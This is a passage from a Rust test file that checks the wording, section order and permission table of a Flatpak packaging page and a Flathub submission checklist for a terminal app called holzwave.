    assert_eq!(planning_labels(&format!("see ({}-{})", "13", "12")), [format!("{}-{}", "13", "12")]);
    assert_eq!(planning_labels(&format!("T-{}-{}", "13", "55")), [format!("T-{}-{}", "13", "5")]);
    assert!(planning_labels(&format!("on 2026-{}-{}", "10", "12")).is_empty(), "inside a date");
    assert!(planning_labels("rows X1 to X7 and 0.0.1-beta2").is_empty());
    assert!(looks_german("das ist nicht gut") && looks_german("Größe") && !looks_german("this is English"));
}

#[test]
fn the_page_has_a_status_box_that_says_not_submitted_and_never_started() {
    let head = squashed(&FLATPAK_PAGE.lines().take(12).collect::<Vec<_>>().join(" "));
    for phrase in [
        "status: not submitted to flathub, never started on a machine",
        "built once in a container on arm64",
        "nobody has started it",
        "every desktop is untried",
        "x86_64 build was not run",
        "it is a beta",
    ] {
        assert!(head.contains(phrase), "the status box of docs/flatpak.md does not say {phrase:?}: {head}");
    }
    assert!(FLATPAK_PAGE.lines().nth(2).is_some_and(|l| l.starts_with("> **Status:")), "the status box is the first thing under the title");
}

#[test]
fn every_finish_argument_is_in_the_page_table() {
    let section = a_section(FLATPAK_PAGE, "## What it costs in sandboxing");
    let rows: Vec<&str> = section.lines().filter(|l| l.starts_with('|')).collect();
    let args = manifest_list("finish-args");
    assert_eq!(args.len(), 9, "the manifest has nine permissions: {args:?}");
    for arg in &args {
        let row = rows
            .iter()
            .find(|row| row.split('|').nth(1).is_some_and(|cell| cell.trim() == format!("`{arg}`")))
            .unwrap_or_else(|| panic!("{arg} has no row in the permission table of docs/flatpak.md"));
        // Three cells: the permission, what it is for, what it costs; none of them empty.
        let cells: Vec<&str> = row.split('|').map(str::trim).collect();
        assert_eq!(cells.len(), 5, "a row has a permission, a purpose and a cost: {row}");
        assert!(cells[2].len() > 10 && cells[3].len() > 10, "the row of {arg} does not say what it is for and what it costs: {row}");
    }
    // The table has no row that the manifest does not have.
    let table: Vec<&str> =
        rows.iter().filter(|r| !r.starts_with("|---") && !r.starts_with("| Permission")).copied().collect();
    assert_eq!(table.len(), args.len(), "the table and the manifest list the same permissions");
    // The text under the table says what the setting does and cannot do.
    let text = squashed(&section);
    for phrase in [
        "removes the sandbox for this app",
        "`host shell` is off by default",
        "never synced",
        "cannot grant the permission",
        "reads `not available`",
        "does not protect the rest of your system",
        "integrations",
        "do not run in a flatpak",
        "--no-talk-name=org.freedesktop.flatpak",
    ] {
        assert!(text.contains(phrase), "the permission section of docs/flatpak.md does not say {phrase:?}");
    }
}

#[test]
fn the_page_says_where_the_data_is_how_to_take_the_network_away_and_what_wsh_is_in_each_kind_of_pane() {
    let page = squashed(FLATPAK_PAGE);
    for phrase in [
        "~/.var/app/ch.holzcloud.holzwave/",
        "app data directory",
        "flatpak override --user --unshare=network ch.holzcloud.holzwave",
        "flatpak override --user --reset ch.holzcloud.holzwave",
    ] {
        assert!(page.contains(phrase), "docs/flatpak.md does not say {phrase:?}");
    }
    let wsh = squashed(&a_section(FLATPAK_PAGE, "## What the Flatpak does not carry: `wsh`"));
    for phrase in ["in a sandbox pane", "no `wsh`", "in a host pane", "cannot see `/app/bin`", "wsh-linux.sh"] {
        assert!(wsh.contains(phrase), "the wsh section of docs/flatpak.md does not say {phrase:?}: {wsh}");
    }
    // Two modes of starting a shell, the default first, and the two notice sentences of the design spec.
    let shell = squashed(&a_section(FLATPAK_PAGE, "## How the shell is started"));
    assert!(shell.find("**sandbox (the default).**") < shell.find("**host (`host shell` on).**"), "the sandbox comes first: {shell}");
    for phrase in [
        "holzwave: this pane runs inside the flatpak sandbox. to use the tools on this computer, turn on host shell in settings.",
        "this flatpak has no permission to run commands on the host",
        "osc 7",
        "is an assumption",
        "flatpak-spawn --host --watch-bus",
    ] {
        assert!(shell.contains(phrase), "the shell section of docs/flatpak.md does not say {phrase:?}");
    }
}

#[test]
fn the_page_has_none_of_the_old_claims_and_no_label_of_the_planning_tree_and_no_german() {
    let page = squashed(FLATPAK_PAGE);
    for stale in [
        "started **on the host**",
        "flathub submission is not planned",
        "would not accept this permission",
        "it is a local build from this repository, never a flathub package",
        "its panes run on the host through `flatpak-spawn --host`, and a shell on the host cannot see",
        "with the network allowed in the build step",
        "(`--share=network` as a build argument",
        "the manifest does not ask for its d-bus name",
        "roadmap",
        "desk-31",
    ] {
        assert!(!page.contains(stale), "docs/flatpak.md still says {stale:?}");
    }
    assert_eq!(planning_labels(FLATPAK_PAGE), Vec::<String>::new(), "labels of the private planning tree in docs/flatpak.md");
    assert!(!looks_german(FLATPAK_PAGE), "docs/flatpak.md is English only");
}

// ---- the owner's checklist for a Flathub submission --------------------------------------------------------------------------

#[test]
fn the_checklist_says_first_that_the_owner_writes_everything_by_hand_and_holds_no_pull_request_text() {
    let head = squashed(&SUBMISSION_PAGE.lines().take(8).collect::<Vec<_>>().join(" "));
    for phrase in [
        "status: not submitted",
        "nothing on this page is a submission",
        "the owner writes the flathub manifest, the metainfo and the pull request by hand",
        "an agent must not open or automate the submission",
        "the files under `packaging/flatpak/` are references",
        "this page contains no text for the pull request",
    ] {
        assert!(head.contains(phrase), "the first lines of docs/flathub-submission.md do not say {phrase:?}: {head}");
    }
    // It is a list of steps with reasons: no block meant to be pasted (no fenced block, no quoted draft of a description or a
    // commit message, no `Add ch.holzcloud...` title) and no pull request template of its own.
    assert!(!SUBMISSION_PAGE.contains("```"), "a fenced block: the page holds steps, not text to paste");
    let text = squashed(SUBMISSION_PAGE);
    for pasted in ["add ch.holzcloud.holzwave", "## description", "### description", "this pull request adds", "i have read"] {
        assert!(!text.contains(pasted), "the checklist holds text that looks meant for a submission: {pasted:?}");
    }
}

#[test]
fn the_checklist_lists_the_steps_in_order() {
    // A step is its numbered line and the indented lines that continue it.
    let mut steps: Vec<String> = Vec::new();
    for line in SUBMISSION_PAGE.lines().skip_while(|l| *l != "## The steps, in order").skip(1).take_while(|l| !l.starts_with("## ")) {
        if line.chars().next().is_some_and(|c| c.is_ascii_digit()) {
            steps.push(line.to_owned());
        } else if line.starts_with(' ') {
            let last = steps.last_mut().expect("a continuation follows a step");
            last.push(' ');
            last.push_str(line);
        }
    }
    let steps: Vec<String> = steps.iter().map(|step| squashed(step)).collect();
    let expected = [
        ("1. **run the flatpak on a linux machine.**", "untested"),
        ("2. **take real screenshots.**", "docs/design/"),
        ("3. **cut the release, and set the tag and the screenshot addresses.**", "no release tag exists"),
        ("4. **prove the domain.**", "/.well-known/org.flathub.verifiedapps.txt"),
        ("5. **decide the beta flow.**", "flathub-beta"),
        ("6. **fork and open the pull request.**", "`new-pr`"),
        ("7. **explain each permission, in your own words.**", "the secret service name"),
        ("8. **read the linter's warning for the host permission.**", "finish-args-flatpak-spawn-access"),
        ("9. **disclose the ai use.**", "readme"),
        ("10. **answer the reviewers.**", "volunteers"),
        ("11. **know the fallbacks before you start**", "most likely to ask"),
    ];
    assert_eq!(steps.len(), expected.len(), "the numbered steps: {steps:?}");
    for (step, (start, keyword)) in steps.iter().zip(expected) {
        assert!(step.starts_with(start), "step out of order or missing: wanted {start:?}, found {step:?}");
        assert!(step.contains(keyword), "the step {start:?} does not say {keyword:?}");
    }
    // The domain step is the owner's, and says where the token goes and that it is free; the permission topics are topics.
    let domain = &steps[3];
    for phrase in ["holzcloud.ch", "dns txt record", "the owner's step", "an agent cannot do it"] {
        assert!(domain.contains(phrase), "the domain step does not say {phrase:?}");
    }
    let permissions = &steps[6];
    for topic in ["the host", "the home folder", "the network", "the ssh agent socket", "the secret service name"] {
        assert!(permissions.contains(topic), "the permission step does not name the topic {topic:?}");
    }
}

#[test]
fn the_checklist_states_the_three_designs_in_the_order_they_are_tried_and_the_first_is_current() {
    let section = a_section(SUBMISSION_PAGE, "## The three designs, in the order they are tried");
    let text = squashed(&section);
    let a = text.find("1. **design a (the current one)").expect("design A first");
    let b = text.find("2. **design b: no permission, a documented override.**").expect("design B second");
    let c = text.find("3. **design c: the setting only outside flathub.**").expect("design C third");
    assert!(a < b && b < c, "the designs are in the order A, B, C");
    for phrase in ["the permission is shipped, a setting decides", "what it costs the person", "a sandbox-only terminal"] {
        assert!(text.contains(phrase), "the designs do not say {phrase:?}");
    }
    assert_eq!(text.matches("what it costs the person").count(), 3, "each design says what it costs the person");
}

#[test]
fn the_checklist_says_what_is_known_and_unknown_about_acceptance() {
    let section = squashed(&a_section(SUBMISSION_PAGE, "## What is known and what is not"));
    for terminal in ["konsole", "wezterm", "blackbox", "ptyxis", "contour"] {
        assert!(section.contains(terminal), "the terminal {terminal} is not named");
    }
    for phrase in [
        "five terminals on flathub ship the permission",
        "read on 2026-11-05",
        "nobody has asked the maintainers",
        "a listing that starts as a beta",
        "a zig toolchain archive",
        "native npm packages",
        "is an opinion of the person who answered",
        "maturity is the reviewers' call",
        "single-maintainer beta",
    ] {
        assert!(section.contains(phrase), "the known-and-unknown section does not say {phrase:?}");
    }
    // The AI rule, and that the page links the README disclosure and the references.
    let page = squashed(SUBMISSION_PAGE);
    for phrase in ["must not contain ai-generated or ai-assisted content", "[readme.md](../readme.md)", "flatpak.md", "unmodified output of a tool"] {
        assert!(page.contains(phrase), "docs/flathub-submission.md does not say {phrase:?}");
    }
}

#[test]
fn the_checklist_has_no_label_of_the_planning_tree_and_no_german() {
    assert_eq!(planning_labels(SUBMISSION_PAGE), Vec::<String>::new(), "labels of the private planning tree in docs/flathub-submission.md");
    assert!(!looks_german(SUBMISSION_PAGE), "docs/flathub-submission.md is English only");
}
